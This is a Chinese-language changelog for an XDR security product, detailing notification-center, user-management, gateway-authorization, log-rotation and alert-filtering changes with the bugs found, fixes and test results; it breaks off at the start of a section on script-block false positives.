# 更新记录

版本号规则：`v2.x.y`，功能迭代升次版本号，问题修复升修订号；提交信息与本节保持一致。

## v2.20.0（2026-12-25）通知中心 + 全局提示重做 + 用户管理真实化 + 进程链检测

这一版有一条贯穿始终的主线：**把界面上"演戏"的地方换成真实功能**。
前一版清掉了一批"假成功"（弹了提示但什么都没发生），这一版继续往下挖，
发现最刺眼的是三处：铃铛永远亮着却点不动、全站错误提示长相与交互不受控、
用户管理的启停/编辑/删除三个按钮都只改前端数组。三者共同点不是样式，
而是**界面在承诺它做不到的事**。

### 一、通知中心（新）

顶栏铃铛此前是 `<el-badge :value="5" is-dot>`，纯硬编码、没有点击行为。
一个永远亮着却点不动的红点，比不显示更容易让人不信任整个界面。

**关键设计：通知不建表，做派生查询。**

建 `notification` 表意味着写告警时要同步写通知、改状态时要同步改、删告警时要级联删——
三处双写必然有一处漏掉，最后出现"告警已处置但红点还在"。
所以 `NotificationService` 每次直接读源表（未处置的严重/高危告警 + 未研判的检测发现），
天然一致。代价是无法支持"已读"状态，折中为未读数只统计**需要决策的**那部分。

**归并：从 228 条降到 6 条。**

首次实测返回 `unread=228`，全是 HIGH/NEW。228 个红点不再传达任何信息，
只会训练用户无视它。查库发现「基线偏差告警: PROCESS」独占 190 条，
于是按 `(agentId, threatType, 归一化标题)` 归并：

```
x190  基线偏差告警: PROCESS                    AGENT-C5A18802691D425F
x25   终端入侵痕迹预警: 发现2项异常              AGENT-C5A18802691D425F
x9    可疑 PowerShell 脚本块                  AGENT-C5A18802691D425F
x2    可疑 PowerShell 脚本块                  AGENT-F6758B508318471B
x1    可疑命令执行: PowerShell 编码命令          AGENT-SMOKE92576029
x1    终端入侵痕迹预警: 发现3项异常              AGENT-F6758B508318471B
```

归并键里**必须含 agentId**：同一个脚本块告警出现在两台终端上，是两件要分别处置的事。
标题要做归一化（`发现2项` / `发现3项` 抹成 `发现N项`，数字统一替换），
否则同一类问题会被拆成多条。

`MAX_SCAN=2000` 兜底，超出时返回 `truncated=true`，面板提示"积压较多，仅显示最近的"。

接口：`GET /api/v1/notifications`（列表）、`GET /api/v1/notifications/unread`（红点）。
**没有写接口**——通知没有"已读"状态可写。

### 二、全站提示重做（toast）

`request.ts` 的拦截器是全站错误提示的唯一出口，原来直接用 `ElMessage`。
自带一个队列（`AppToast.vue` + `toastStore.ts`）按规格重绘：顶部居中、距顶 12px、
min-height 40、圆角 16、白面渐变、双层阴影、500ms 落场、900ms 一次性扫光、
悬停暂停计时、最多同时 3 张。

**降级是保命线**：`toast()` 在 `mounted=false` 时自动退回 `ElMessage`。
如果新组件因为任何原因没挂载，全站就变成"点了没反应、也没有任何报错"，
这是最难排查的一类故障。所以 `request.ts` 里刻意保留两种提示并存，而不是直接替换。

`forceLogout` 改用 `notify.warning` 并固定 key `session-expired`：
并发 3 个请求同时 401 时只出现一张卡片，不会堆三张一样的。

### 三、用户管理真实化

启停、编辑、删除三个按钮此前都只改前端数组。现在接真实接口：

- `PUT /users/{id}/status`：**失败必须回滚开关**——`el-switch` 是 v-model 双向绑定，
  用户一点 UI 就变成新状态了，请求失败还留在新状态会出现"页面显示已禁用、
  实际还能登录"，比不提示更危险。
- `PUT /users/{id}`：**不接受 loginName 与 password**。改登录名会让历史记录里的
  操作人对不上，改口令要走专门的接口。
- `DELETE /users/{id}`：走逻辑删除（`BaseEntity` 的 `@TableLogic`），
  该账号再也登不进，但历史 `handled_by` 仍可回溯。
- 内置 `admin` 不可禁用、不可删除（运维误点自己那条会让整个系统登不进去）。

**这三个接口必须在服务侧判 ADMIN。** 网关只做身份透传、不做角色鉴权
（全仓此前只有 insight 的 LLM 配置接口自己判了），"取不到角色就放行"等于给出一条
绕过路径，而这个接口能删管理员。实测：用离线签的 `role=OPERATOR` 令牌走网关去删 admin，
返回 403「仅管理员可管理用户账户」——证明吃的是真实令牌角色，不是伪造头。

组织架构树暂未接入后端，三个写按钮改为**明确禁用**并说明原因，
不再假装成功。

### 四、进程链检测（只检测不告警）

Go 探针新增 `detect_chain.go` 六条规则（可疑父进程、伪装进程、反弹 Shell 等），
结果写入 `detection` 表而**不生成告警**——用户要先看误报率再决定是否告警。
`AlertService` 的 `DETECT` 分支明确注释了这一点，回归测试里有对照断言守着。

### 五、修掉的两个真实缺陷

1. **`GlobalExceptionHandler` 把所有业务异常都回成 HTTP 400**
   （`@ResponseStatus(BAD_REQUEST)` 写死）。导致 403 越权、404 不存在、
   503 依赖不可用全都表现为 400。改为 `ResponseEntity.status(HttpStatus.resolve(code))`。
   二次坑：`HttpStatus.valueOf(599)` 只认已注册标准码，遇未注册值直接抛
   `IllegalArgumentException`，把"返回业务错误"变成"处理器自己崩了"→ 必须用 `resolve()`；
   而 `resolve(200)` 会返回 `OK`，于是抛了异常却回 200，探针收到 200 就不再重试、
   数据静默丢失 → 必须加 `!status.isError()` 降级到 400。

2. **`insert` 走 `apply(sqlCondition(), sqlArgs())` 在非管理员下 500**。
   MyBatis-Plus 的 `apply(String, Object...)` 不认 JDBC 的 `?` 占位符
   （按 `{0}` 文本替换），传了参数找不到占位符直接抛异常。
   表现是**非管理员 500、管理员正常**，这种不对称在开发自测时几乎发现不了。
   全仓统一改为逐级 `eq`。

### 六、清掉的一批"界面在演戏"

- 6 处双弹窗（保存后又弹一个 ElMessage，toast 已经提示过了）
- 合规页「结果自动刷新到本页」→ 代码里根本没有轮询
- 策略页「功能演示：此处将调用物理删除接口」→ 后端确实没有 DELETE

### 验证

- `scripts/notice_ui_test.py` **61 项全过**：铃铛数字与接口对齐、面板 344px/24 圆角、
  归并次数 ×N 可见、长文本 320px 窄屏不溢出、连续 5 条裁到 3 条、
  带按钮的 toast 在弹窗打开时排队、容器未挂载时降级到 ElMessage、
  reduced-motion 下仍可见、Esc 可关闭、控制台无异常。
- `scripts/user_ui_test.py` 19 项、`scripts/user_admin_api_test.py` 30 项、
  `scripts/detection_e2e_test.py` 31 项、Go 进程链单测 52 项全过。
- 生产产物（非 dev）实测：令牌失效触发的 toast `top=12`、水平居中偏移 0，
  走的正是 `notify.warning` 路径。

### 已知局限

- 通知无"已读"状态（派生视图的固有代价）。
- 组织架构树的维护仍只在前端，写操作已禁用。
- 通知面板与 toast 的层级共存靠 `popover="manual"` 进 top layer 解决；
  带按钮的 toast 已有"等 modal 关闭"逻辑，但 modal 判据只认 `.el-overlay`，
  非 Element 实现的弹层不会被识别。

## 探针 3.2.3（2026-12-24）Linux 探针日志轮转

### 问题

`/opt/xdr-agent/logs/agent.log` **没有轮转，会无限增长**。

对比两端实现差异：
- Windows 版 Python 探针 `agent/core/logger.py` 用
  `RotatingFileHandler(maxBytes=10MB, backupCount=5)`，上限 60MB；
- Go 版 `setupLogger` 只是 `os.OpenFile(..., O_APPEND)`，**没有任何大小或数量限制**；
- 系统 `/etc/logrotate.d/` 里也没有 xdr-agent 的配置。

稳定运行时增长很慢（心跳 5 分钟一条），但**网络断开时会疯狂重试**：
客户端日志里 `15:06:10` → `15:06:32` 那段连接失败，每 5 秒写一条
`发送失败 /api/v1/events（第 N 次），5s 后重试`。无人值守终端上这就是隐患。

### 修法

新增 `logrotate.go`，自实现 `io.Writer`（不引第三方库，保持零依赖三架构）：

- 写入前判断 `size + len(p) >= maxBytes` 则先滚再写；
- 滚动顺序：`agent.log.N` → `agent.log.N+1`（从最老开始挪，避免互相覆盖），
  当前文件 → `agent.log.1`；
- **rename 后必须重新 open**——老 `*os.File` 仍指向已改名的 inode，
  继续写会写进备份文件、当前路径一直不存在。这是最容易踩的坑，
  单测专门覆盖（见下）；
- rename 失败（跨设备/权限）时回退到截断，保证不触发无限增长；
- `backup_count=0` 时只保留当前文件，直接删除旧文件；
- 参数兜底：`maxBytes` 下限 64KB、`backups` 负数归零。

`setupLogger` 的返回值由 `*os.File` 改为 `io.Closer`（轮转后每份备份都曾是
当前文件，不关会泄漏 fd）。日志文件打不开时退化为只写 stdout，
**不阻止探针启动**——磁盘满/权限错让终端彻底离线，比丢日志严重得多。

配置项与 Python 版同名，便于两端共用模板：

```yaml
logging:
  max_bytes: 10485760   # 10MB
  backup_count: 5       # 合计约 60MB
```

### 验证

单测 7 项（`logrotate_test.go`），容器内交叉编译后跑：

| 测试 | 断言 |
|---|---|
| `RollsOver` | 真滚动、当前文件不超限、备份数不超 `backup_count`、总量受控 |
| `ResumesInNewFile` | rename 后重新 open（最后一条日志在当前文件、不在备份里） |
| `CloseIdempotent` | 重复 Close 返回 nil、关闭后写入不 panic |
| `ZeroBackups` | `backup_count=0` 只留当前文件、无残留 `.1` |
| `SanitisesArgs` | 非法参数被兜底，不会永不滚动 |
| `ConfigParsed` / `Defaults` | `logging.*` 真被读进来；缺省回落 10MB×5 |

**断言有效性做了变异测试**：故意把滚动后的 `return w.open()` 改成 `return nil`，
`RollsOver` 与 `ResumesInNewFile` 立刻变红（`第 655 次写入失败: invalid argument`），
证明断言不是装饰。

真实进程端到端（容器内 `max_bytes=64KB`、预置 65KB 旧日志）：
轮转发生、旧内容进 `.1`、新日志写当前文件、无 `.3`、当前文件 3.2KB。
另跑 95 秒持续重试，日志滚到 63KB 触发一次轮转，上限未被突破。

全量测试 45 项 / 90 个 RUN-PASS 行，全绿。

### 附带说明（未改，留作记录）

Linux 版开机自启**已有**：`install.sh` 执行 `systemctl enable`，
unit 为 `WantedBy=multi-user.target`，并带 `Restart=always` + `RestartSec=5`。
客户端实测 `is-enabled=enabled`、`is-active=active`、`NRestarts=0`。

已知局限：无 systemd 的极简系统不自启（脚本会打印提示）；
若运维另配 logrotate，**只可用 `copytruncate`**，默认 create 模式会让探针
继续写被改名后的 inode。

## v2.19.2（2026-12-24）修告警 IP 筛选恒为 0

本地自测 v2.19.0 时，#3 那组 IP 断言有一条失败：`ipAddress=127.0.0.1 能查到 → total=0`。
查下去不是测试写错，而是**展示口径与筛选口径又一次分叉**——单位字段上一轮修好了，
IP 被漏掉。

### 根因

- **展示**：`backfillOwners` 在列表返回时从资产库把 `ipAddress` 补进内存对象，
  所以界面上每行都显示 IP（形如 `172.31.208.1`）。
- **筛选**：`query.like("ip_address", ...)` 查的是 `alert` 表自己那一列，
  而该列只在告警**入库那一刻**由 `applyOwner` 写入。存量 271 条全是 NULL：

```sql
SELECT ip_address, COUNT(*) FROM xdr_threat.alert GROUP BY ip_address;
-- NULL    271
```

于是界面上看得到 IP、按 IP 一筛 0 条。与 v2.16.0 那个「单位筛选」缺陷完全同源，
当时用「反查 agentId 集合 + `agent_id IN (...)`」修过单位，IP 沿用了 `like` 没跟上。

### 修法（与单位同一套机制，不另起炉灶）

| 层 | 改动 |
|---|---|
| asset-service | 新增 `GET /api/v1/assets/internal/agents/by-ip?ip=` → `findAgentIdsByIp` |
| threat-service | 新增 `resolveAgentsByIp`（带 60 秒缓存，与单位缓存同 TTL/同上限/同清空策略） |
| 查询条件 | `like(ip_address)` **OR** `agent_id IN (该 IP 上的终端)`，包一层 `and(...)` 防 or 旁路其他条件 |

降级方向与单位一致：资产服务不可用时返回空列表，退化为「只按 alert 自有列筛」，
**绝不退化成筛出全部**（那是更危险的降级方向）。

### 顺带修掉一个空壳测试

`scripts/usb_server_filter_test.py` 的「落库结果」段只 `print` 一行标题就 `return 0`
——名为测试、实为空壳，服务端过滤生效与否都会"跑完不报错"。补上三条断言
（条数恰好相等 / 应保留的都在库 / 应丢弃的都不在库），并改为**直接查库**
而非查接口（用接口验接口等于自己证明自己）。

补断言后又暴露一个比对陷阱：Windows 设备路径用反斜杠，`mysql -N` 输出会把
反斜杠转义成两个，直接 `==` 会把"在库"误判成"不在库"（曾报 3 条假失败），
须规范化后再比。

同时修 `usb_server_filter_test.py` 的接口路径：`/api/v1/assets/sync` 少了
`/internal` 段，一直返回 500。

### 验证

| 项 | 结果 |
|---|---|
| `alert_query_e2e.py`（真实 HTTP） | **35 项通过 / 0 失败**（修复前 34 通过 1 失败） |
| `alert_ip_filter_e2e.py`（新增） | 13 项通过 / 0 失败 |
| `alert_ip_ui_check.py`（新增，真实 Chrome） | 6 项通过 / 0 失败 |
| `filterbar_ui_check.py`（6 个列表页） | 全部通过 |
| `GatewayAuthzCheck` | 22 项通过 |
| `usb_server_filter_test.py`（补断言后） | 落库 3 条，应保留全在、应丢弃全不在 |

界面实测：筛选前「共 271 条」→ 按 IP `172.31.208.1` 筛选后「共 268 条」，
且结果每行 IP 都真含该值。修复前该条件恒为 0 条。

## v2.19.1（2026-12-24）修终端登记信息 403 + 探针 4xx 谎报成功

一台 Linux 终端（`AGENT-288BD070D9120C97`）接入后发现：终端在页面上显示在线、
策略能下发、事件能上报，但**登记信息（单位/责任人）永远是空的**。
顺着查下去发现是两个独立缺陷，而且第二个让第一个更难被发现。

### 一、网关：二态异或判定无法表达"两类令牌都允许"（线上已修）

`JwtAuthFilter` 的判定是：

```java
boolean agentToken = TOKEN_TYPE_AGENT.equals(tokenType);
boolean agentOnlyPath = isAgentOnlyPath(method, path);
if (agentToken != agentOnlyPath) {
    return forbidden(exchange);      // 403
}
```

这是**异或**：每条路径只能属于"仅探针"或"仅用户"，没有第三态。
而 `/api/v1/assets/{agentId}/asset-user` 恰恰需要两边都能访问
（探针开机上报登记信息 + 运维在页面补填）。二选一都是坏的：

| 放法 | 探针（Agent 令牌） | 管理员（用户令牌） |
|---|---|---|
| 放进 agentOnly | 放行 | **403** |
| 不放进 agentOnly | **403（线上实际）** | 放行 |

`agentIdMatchesPath` 里早就写了 asset-user 的归属校验分支，说明原意是要放行的，
但那行代码因为探针根本进不来而成了死代码。

改为三态判定，抽出 `pathAllows(agentToken, method, path)` 作为唯一口径：

```java
boolean pathAllows(boolean agentToken, HttpMethod method, String path) {
    boolean agentOnlyPath = isAgentOnlyPath(method, path);
    if (agentToken) {
        return agentOnlyPath || isSharedPath(method, path);   // shared 也可
    }
    return !agentOnlyPath;
}
```

新增 `isSharedPath`，目前只含 `POST /api/v1/assets/*/asset-user`。
探针走 shared 路径时**仍要过 `agentIdMatchesPath`**，只能写自己，没放松边界。

### 二、校验器只断言了一半，所以缺陷一直没被拦住

`scripts/GatewayAuthzCheck.java` 原来只有这一条相关断言：

```java
check("asset-user 不在 agentOnly 列表（用户令牌可写）", !agentOnly, ...);
```

而旧判定下"不在 agentOnly"**恰好等于**"Agent 令牌必被 403"——断言方向与真实需求
相反，测试却一直是绿的。这不是"漏测"，是"测错了方向"。

改为直接反射调真实的 `pathAllows`，把「令牌类型 × 路径」完整矩阵钉住，
并新增 `scripts/GatewayAuthzDiff.java` 做新旧对照实验，用真实类分别按两套公式求值：

```
Agent POST /assets/xxx/asset-user   旧:拒绝  新:放行   <== 旧实现错误
User  POST /assets/xxx/asset-user   旧:放行  新:放行
其余 10 格                           新旧完全一致（无回归）
```

### 三、探针：4xx 被当作成功，失败后再不重试（Go 3.2.0 → 3.2.2）

`comm.go` 的 `postWithRetry` 里：

```go
if status >= 400 && status < 500 && status != 408 && status != 429 {
    c.logger.Printf("发送被拒绝 %s: HTTP %d", endpoint, status)
    return nil        // ← 把"失败"返回成了"成功"
}
```

"4xx 不重试"是对的（坏数据不该反复重放），但 `return nil` 让调用方以为成功。
后果连锁：

- `maybeReportUserInfo` 把 `userInfoSent` 置 `true` → **403 之后再没重试过**，
  登记信息永久丢失，而日志写着"终端登记信息已上报"；
- `SendHeartbeat` 把 403 当心跳成功 → 终端"看起来在线"，服务端没有记录。

修法是把"不重试"和"算成功"分开表达：**不重试，但如实返回错误**。
`SendEvent` 用 `_ =` 丢掉返回值，行为不变（4xx 仍静默丢弃不入队）。

同时修 `runHeartbeat` 里 `markSuccess("HEARTBEAT")` 写在 `if` 外面、
心跳失败也标记成功的问题——谎报成功比明确失败更难排查。

新增 `comm_4xx_test.go`（403/400/404 三态 × 不重试/不入队/必报错三层），
并做对照实验：旧代码上该测试确实失败，报"4xx 不能返回 nil"。

### 四、验证

| 项 | 结果 |
|---|---|
| `GatewayAuthzCheck` | 22 项全通过 |
| 新旧实现对照（11 格矩阵） | 仅 1 格变化，正是 403 那格 |
| Go 测试套件（容器内 Linux） | 32 项通过 / 0 失败 |
| 探针持自身令牌打 asset-user | HTTP 200（修复前 403） |
| 落库结果 | `央企集团 / 数科公司2 / 网安部 / zw2`，hex 校验中文正确 |
| 探针自身上报 | `18:45:17 终端登记信息已上报`，无 403，`updated_at` 吻合 |
| 终端状态 | `ONLINE`，版本 3.2.2，心跳 18:45:17 |
| 网关启动 ERROR | 0 |

回退点：网关 `api-gateway-1.0.0-SNAPSHOT.jar.bak-v2171`，
客户端 `/opt/xdr-agent/xdr-agent.bak-3.2.0`。

## v2.19.0（2026-12-24）统一列表查询区 + 告警导出/批量处置/事件归并

六个列表页的查询区此前各写一套：资产页 4 个条件、基线页 2 个、策略与用户页基本没有、
合规页只有一个搜索框，宽度与间距全靠各页局部 CSS。本轮抽出统一组件 `FilterBar`，
条件覆盖「列表上展示的要素」，并补上单位列。同时把告警页缺的处置闭环能力补齐。

### 一、统一查询组件 `FilterBar`

新增 `xdr-frontend/src/components/common/FilterBar.vue`，声明式接收字段清单：

```ts
export interface FilterField {
  key: string
  label: string
  type?: 'input' | 'select' | 'datetimerange'
  placeholder?: string
  width?: number
  options?: { label: string; value: any }[]
  immediate?: boolean
  display?: (v: any) => string   // 回显时枚举转中文
}
```

内置四件事，各页不再重复实现：条件回显胶囊（点 × 清单一条件并重查）、
查询/重置按钮、四个时间快捷项（1h / 24h / 7d / 30d）、1280px 窄屏折行。

**空串一律不传后端**：空串会被当作有效条件去匹配，表现为「什么都没填却筛出 0 条」。

### 二、六个列表的接入结果

| 页面 | 查询条件 |
|---|---|
| 资产 | 资产身份 / 操作系统 / 在线状态 / 所属单位 / IP 地址 / 责任人 |
| 告警 | 关键词 / 威胁级别 / 处理状态 / 告警类型 / 受影响终端 / 所属单位 / 责任人 / 发现时间 |
| 基线 | 终端 / 所属单位 / 责任人 / 合规状态 / 快照时间 |
| 策略 | 策略或绑定对象 / 生效层级 / 启用状态 |
| 用户 | 账号或姓名 / 角色 / 服务状态 / 所属单位 |
| 合规 | 检查项或修复建议 / 评估结论 / 严重级 |

后端同步补齐条件（此前多数接口只能全量返回）：

- `GET /assets` 支持 `unit`（跨级模糊，一二级 + 部门）、`ipAddress`；
- `GET /baselines` 支持 `agentId` / `status` / `unit` / `startTime` / `endTime`；
- `GET /policies` 支持 `keyword` / `scope` / `status` / `targetId`；
- `GET /auth/users` 支持 `keyword` / `role` / `status` / `unit`。

### 三、顺带修掉的六个真实缺陷

1. **策略列表「生效层级」恒显示「单机定制」**：表里列名是 `scope`，前端一直读
   `row.level`（恒 `undefined`，落到 else 分支），把「全局基准」显示成「单机定制」。
2. **前端「所属单位」列恒为空**：模板绑的是 `prop="unit"`，而 `Baseline`/`Alert`
   实体都没有这个字段，只有 `unitLevel1..4`。改为拼四级路径，全空时显式写「未分配单位」
   ——留白会让人以为列渲染坏了。
3. **按单位筛选在告警页几乎永远筛不到**：`alert.unit_level1..4` 只在告警**入库那一刻**
   由 `applyOwner` 写入，存量告警与「先出告警、后登记单位」的终端这些列一直是空。
   修法是双口径取并集：`四列任一 LIKE ? OR agent_id IN (该单位下的终端)`，
   后者由新增的 `GET /assets/internal/agents/by-unit` 反查（60 秒缓存）。
   这样单位口径始终以资产库为唯一真相，单位变更后立刻生效，也不用迁移历史告警。

   > **补记（同日复验）**：双口径写完、SQL 校验 9/9 全绿、单测也都通过，
   > 但真实请求仍返回 0 条。根因是第二层：
   > `restTemplate.getForObject(String url, ...)` 会走 `UriTemplateHandler`，
   > 把已经 `URLEncoder.encode` 过的 `%E4%BA%BA` 里的 `%` 当成普通字符**再编一次**
   > → `%25E4%25BA%25BA`，资产服务解出来是字面量 `"%E4%BA%BA..."`，模糊匹配恒不命中。
   > 同一请求改成 `getForObject(URI.create(url), ...)` 后立刻命中。
   >
   > 这类缺陷的可怕之处：不抛异常、不打日志、SQL 全对、单测全绿，
   > 只有真发一次中文请求才暴露，且现象与「该单位确实没有数据」完全一样。
   > 已全仓排查同类写法：`insight-service` 的 `InsightQueryClient.getMap` 与
   > `BoardQueryClient` 的 `getMap`/`getList` 共 3 处同样是 String 传参
   > （智能体的中文关键词检索因此一直搜不到），一并改为 `URI.create`。
4. **用户列表把口令哈希吐给前端**：`listUsers` 原来把整行（含 BCrypt 哈希）
   序列化下发，现已置空。
5. **资产导出条件比列表少两个**：`listForExport` 收的是 7 个位置参数，列表走
   `buildAssetQuery(AssetQuery)`，两条路径各拼一遍条件。本轮列表新增 `unit` /
   `ipAddress` 后导出没跟上——页面上筛出 3 台、导出的 CSV 却是 36 台。
   导出不分页、直接吐全量，**条件少一个不报错、不告警，只让人拿到一份比界面能看到的多
   的台账**。改为 `listForExport(AssetQuery, ids, limit)`，条件只剩一处实现。
6. **筛得出、但每行都写「未登记」**：这是双口径修好之后暴露的第二层问题。
   筛选走「资产库反查」（按单位能筛出 233 条），而列表里的单位列读的是
   `alert.unit_level1..4`——这些列只在告警**入库那一刻**写入，存量告警全空。
   于是界面上是「筛出 233 条，每行所属单位都写着未登记」，用户必然判定功能是假的。
   修法：新增 `GET /assets/internal/owners?agentIds=...` 批量取归属，
   列表按页（≤200）回填**仅当字段为空时**，导出按批（200/批）同样回填。
   只补空字段是有意的：告警入库时写入的归属是「事件发生那一刻」的快照，
   用今天的归属覆盖历史快照，会让三个月前的告警突然改到新单位名下，追溯失真。
   **筛选口径与展示口径必须合一**——筛不出来只是"没数据"，筛出来却对不上是"数据错了"，
   后者更难解释。

### 四、告警页补三项处置能力

- **导出 CSV**：`GET /alerts/export`。复用 `buildQuery` + `applyDataScope`，
  所以「导出结果 ⊆ 列表可见范围」是结构性保证，而不是靠两处代码写得一样；
  带 UTF-8 BOM（否则 Excel 打开中文列乱码），上限 50000 行。
- **批量处置**：`PUT /alerts/batch-status`。逐条 `DataScope.allows()` 校验，
  越权与不存在一律计入 `skipped` 并计数——不区分二者，避免用批量接口探测 id 是否存在；
  单次上限 500 条。前端在 `skipped > 0` 时必须提示，否则用户以为全成功了。
- **事件归并视图**：`GET /alerts/groups`，归并键 `agent_id + threat_type + title`。
  归并必须在数据库层做：前端聚合会破坏分页（20 条原始记录合成 3 组后页码全乱）。
  实测 271 条 → 42 组（压缩 6.5 倍），单台终端的「基线偏差告警: PROCESS」
  193 条 → 1 组、持续 2 天。

### 五、关键坑（都有校验器守着）

1. **`MAX(level)` 是字典序陷阱**：`CRITICAL < HIGH < LOW < MEDIUM`，`MAX` 得出
   `MEDIUM`，把「最高级别」算成中危。必须先映射成数值取最大再映回文本。
2. **`only_full_group_by`（ERROR 1055）**：`CASE ... ELSE level END` 中的 `level`
   被判为非聚合列。**这个问题结构校验 8/8 全绿也查不出来，只有真跑数据库才暴露。**
   ELSE 分支必须写常量 `'UNKNOWN'`。
3. **`buildQuery` 必须保持纯函数**：`scripts/AlertQuerySqlCheck.java` 用反射直接调它
   并传 `new AlertService(null,null,null,null)`，一旦方法内发起 HTTP 立刻 NPE。
   所以跨服务取数放在调用方，结果通过 `buildQuery(q, unitAgents)` 重载传入。
4. **`and(...)` 分组**：单位条件的 `or` 若与 `level`/`status` 平级，会变成
   「满足单位 OR 满足等级」，结果里混进不符合其他条件的行，看起来像「筛选没生效」。
5. **`RestTemplate` 传 `String` 会二次编码已编码的 URL**：调用方自己
   `URLEncoder.encode` 之后，`%` 被 `UriTemplateHandler` 再编一次。
   修法只有一条：**拼好的 URL 一律 `URI.create(url)` 后传 URI 对象**。
   判断某处是否中招的方法——看参数里有没有可能含中文/空格，有就必须传 URI。
   `resolveOwner` 这类只拼 ASCII 的 `agentId` 不受影响，可以保留 String 传法，
   但为了"一眼能看出哪种是对的"，新代码统一用 URI。

### 六、校验

- `scripts/filterbar_ui_check.py`（新增）：六个页面真实 Chrome 截屏 + 几何断言
  （查询按钮是否被挤出视口、是否横向溢出、查询条字段是否齐全）。
  横向溢出必须拿 `scrollWidth` 比 `offsetWidth`，不能比 `clientWidth`——后者不含
  纵向滚动条宽度（约 15px），有纵向滚动的页面天然差十几像素，会被误判成溢出。
- `scripts/AlertUnitSqlCheck.java`（新增，9 项）：单位筛选双口径、空集合退化、
  无条件三态。**并做过反向验证**：把 `or().in("agent_id", agents)` 删掉，
  A1/A4 立刻 FAIL，确认不是空壳。
- `scripts/RestTemplateUriCheck.java`（新增，6 项）：用**真实 RestTemplate**
  对比 `getForObject(String)` 与 `getForObject(URI)` 在中文参数上的结果差异。
  核心断言是 C1「两种传法结果必须不同」——只断言"修复生效"不够，
  因为换个不含中文的字段来验证照样能过。另含 E1 直接反射调真实的
  `AlertService.resolveUnitAgents`，F1 验证无单位条件时不发跨服务请求。
- `scripts/resttemplate_encoding_test.py`（新增，2 项）：Python 侧的编码基线，
  复现"双重编码恒命中 0 条"作为回归锚点，任何人把 URI 改回 String 都会在这里现形。
- `scripts/mapper_guard_test.py` 76 项、`datascope_test.py`、`datascope_sql_test.py`、
  `authz_hardening_test.py`（29）、`header_encoding_test.py`（31）、
  `AlertQuerySqlCheck.java`（23）全通过。

### 七、遗留

- `xdr-frontend/src/views/policy/PolicyListView.vue` 仍未被任何路由引用：
  `/policy` 进入的是配置表单页 `PolicyView.vue`，「策略清单」已并入其下半部分。
  已在文件头加说明，避免后来者改错文件。
- 本地库 36 台资产仅 3 台登记了单位，告警侧单位列大部分为空属数据现状，
  不是筛选失效——双口径上线后，只要资产登记了单位就能筛到。

## v2.18.2（2026-12-23）威胁告警丰富查询条件

原查询只能按等级 / 状态 / 终端 / 类型 / 四级单位 / 责任人过滤，现场排查最常用的
三个维度全缺：**时间范围、关键词、IP**。只能翻页肉眼找。

**新增条件**

| 参数 | 语义 | 匹配方式 |
|---|---|---|
| `startTime` / `endTime` | 发现时间范围 | ISO-8601 绑定，起止倒挂自动交换 |
| `keyword` | 跨 title / description / agentId / ipAddress | 模糊，OR 并集 |
| `ipAddress` | 受影响终端 IP，支持只填网段 | 模糊（`192.168.1.`） |
| `unit` | 跨 unit_level1..4 | 模糊，四级各试一次取并集 |
| `threatType` | 告警类型 | 下拉选择，含全部枚举 |

**顺带修掉三个问题**

1. **`unit` 参数静默失效**（真实缺陷）：前端早就在传 `unit`，后端 `listAlerts`
   从未声明该参数。Spring 直接忽略未知参数，表现为「输入单位后点查询，一条没少」——
   筛选框看起来能用，实际完全没生效。
2. **`size` 无上限**：原先放任客户端传 `size=100000`，等于一条一次拉全表的旁路。
   现夹到 `[1, 200]`。
3. **翻页重复/丢行**：`created_at` 精度到秒，同秒落库的多条告警若无稳定次序，
   MySQL 不保证返回顺序。补 `id` 作次级排序键。

另把 11 个同类型位置参数改为 `AlertQuery` 对象：全是 `String` 时
「传错一格」编译期发现不了，只表现为筛选结果不对。

**关键风险：`and(...)` 分组**

新增的 `keyword` / `unit` 都是 `query.and(w -> w.like(..).or().like(..))`。
若某处写成顶层 `or()`，生成的 SQL 变成

```sql
... AND level = ? AND title LIKE ? OR description LIKE ?
```

而 SQL 的 `AND` 优先级高于 `OR`，等价于 `(level AND title) OR description` ——
**等级、状态、组织裁剪全部被旁路**，且不报任何错，只是返回大量不匹配的行。
更麻烦的是：管理员走 `unrestricted()` 不裁剪，`admin` 点一遍验收 100% 看不出来
（v2.16.1 踩过同类坑）。

因此新增 `scripts/AlertQuerySqlCheck.java`，用**真实 MyBatis-Plus** 调用生产代码
`AlertService.buildQuery()` 并打印生成的 SQL 片段逐项断言 —— 不写等价实现，
因为等价实现只能证明「我以为 MP 会加括号」，证明不了它真的加了。

**反向验证（必须做）**：故意把 `and(...)` 改成 `or()` 后，校验器报 4 项失败
（A2 / A3 / D1 / D2），确认它不是永远通过的空壳。

反向验证同时抓出校验器**自身**的缺陷：首版按「OR 的括号深度 ≥ 1」判断，而
MP 永远把整个条件包一层 `WHERE (...)`，分组完全丢失时 OR 也落在 depth=1，
照样 PASS。门槛已改为 **depth ≥ 2**。

**验证结果**

| 脚本 | 结果 | 覆盖 |
|---|---|---|
| `AlertQuerySqlCheck.java` | 23/23 | 真实 MP 生成 SQL、注入绑定、时间边界 |
| `alert_query_e2e.py` | 35/35 | 真实 HTTP：绑定、分组、分页裁剪、注入防护 |
| `alert_query_scope_e2e.py` | 20/20 | 受限账号下条件不得旁路组织裁剪 |
| `alert_ui_filter_test.py` | 28/28 | 真实 Chrome：控件齐全、无溢出、回显与重置 |
| `mapper_guard_test.py` | 68/68 | 既有静态守卫无回归 |
| `datascope_test` / `datascope_sql_test` / `authz_hardening` / `header_encoding` | 全通过 | 裁剪与鉴权口径未漂移 |
| `web_api_check.py` | 16/17 | 唯一失败是本地缺 Linux 探针包，与本次无关 |

`scope_e2e` 专门断言：受限账号叠加 `keyword` / `unit` / 超宽时间范围 / 四条件叠加时
可见量均不膨胀；按 id 直取他单位详情被拒且**不是 403**（403 可枚举）；
并反向确认本单位详情能打开 —— 否则「一律拒绝」也能通过前一条断言，
而那会让所有人都打不开自己的告警。

附带新增 `alert_query_fixture.py`：本地库 `ip_address` / `unit_level*` 四列
**全部为空**（271 条 0 条有值），IP 与单位筛选根本走不到，等于绕过。
该脚本写 10 条受控样本（三组网段 × 完整四级 / 缺四级 / `-` 占位符 / 未登记），
用完 `--cleanup` 物理删除。

**前端**：筛选区 5 个控件扩到 9 个，新增「当前条件」回显胶囊。
回显只反映**已提交**的条件而非输入框实时状态 —— 否则「改了框没点查询」
会被误判成「筛选没生效」。UI 实测 1574px 视口下无横向溢出、查询按钮完整可见。
表格标题与类型枚举改单行省略 + 悬浮看全文，避免中文标签折行把行高撑成三行。

## v2.18.1（2026-12-23）修复脚本块告警误报并提炼可读 payload

线上 11 条「可疑 PowerShell 脚本块」告警**全部是误报**，且证据完全看不懂。
两个问题各有独立根因。

**误报根因（三个叠加缺陷）**

